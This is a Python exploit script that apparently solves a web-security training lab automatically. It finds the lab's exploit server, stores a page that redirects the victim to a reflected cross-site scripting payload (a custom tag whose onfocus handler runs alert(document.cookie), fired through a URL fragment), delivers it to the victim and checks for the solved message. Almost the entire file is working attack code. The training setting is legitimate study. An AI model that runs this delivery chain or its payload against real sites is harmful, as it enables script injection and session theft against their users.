import requests
import sys
import time
import urllib3
from bs4 import BeautifulSoup

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def get_exploit_host(s, url):
    r = s.get(f"{url}/", verify=False, proxies=proxies, timeout=10)
    soup = BeautifulSoup(r.text, "html.parser")
    link = soup.find("a", attrs={"id": "exploit-link"})
    if not link:
        return None
    return link["href"].rstrip("/")

def store_exploit(s, exploit_host, url):
    data = {
        "urlIsHttps": "on",
        "responseFile": "/exploit",
        "responseHead": "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8",
        "responseBody": f'''
        <script>
        location = '{url}/?search=%3Ctest+onfocus%3D%27alert(document.cookie)%27+id%3D%27x%27+tabindex%3D%271%27%3E#x'
        </script>
''',
        "formAction": "STORE",
    }
    r = s.post(exploit_host, data=data, verify=False, proxies=proxies, timeout=10)
    return r.status_code == 200


def deliver_to_victim(s, exploit_host):
    r = s.get(f"{exploit_host}/deliver-to-victim", allow_redirects=False,
              verify=False, proxies=proxies, timeout=10)
    return r.status_code == 302


def check_solved(s, url, retries=5, delay=1.5):
    for attempt in range(retries):
        r = s.get(f"{url}/", verify=False, proxies=proxies, timeout=10)
        if "Congratulations" in r.text:
            print("[+] Lab solved!")
            return True
        if attempt < retries - 1:
            time.sleep(delay)
    print("[-] Lab not solved yet")
    return False

def main():
    if len(sys.argv) != 2:
        print(f"[+] Usage: {sys.argv[0]} <URL>")
        sys.exit(0)

    url = sys.argv[1].strip().rstrip("/")
    s = requests.Session()

    exploit_host = get_exploit_host(s, url)
    if not exploit_host:
        print("[-] Failed to find exploit server link")
        return False
    print(f"[+] Found exploit server: {exploit_host}")    

    if not store_exploit(s, exploit_host, url):
        print("[-] Failed to store exploit")
        return False
    print("[+] Stored exploit")

    deliver_to_victim(s, exploit_host)
    check_solved(s, url)


if __name__ == "__main__":
    main()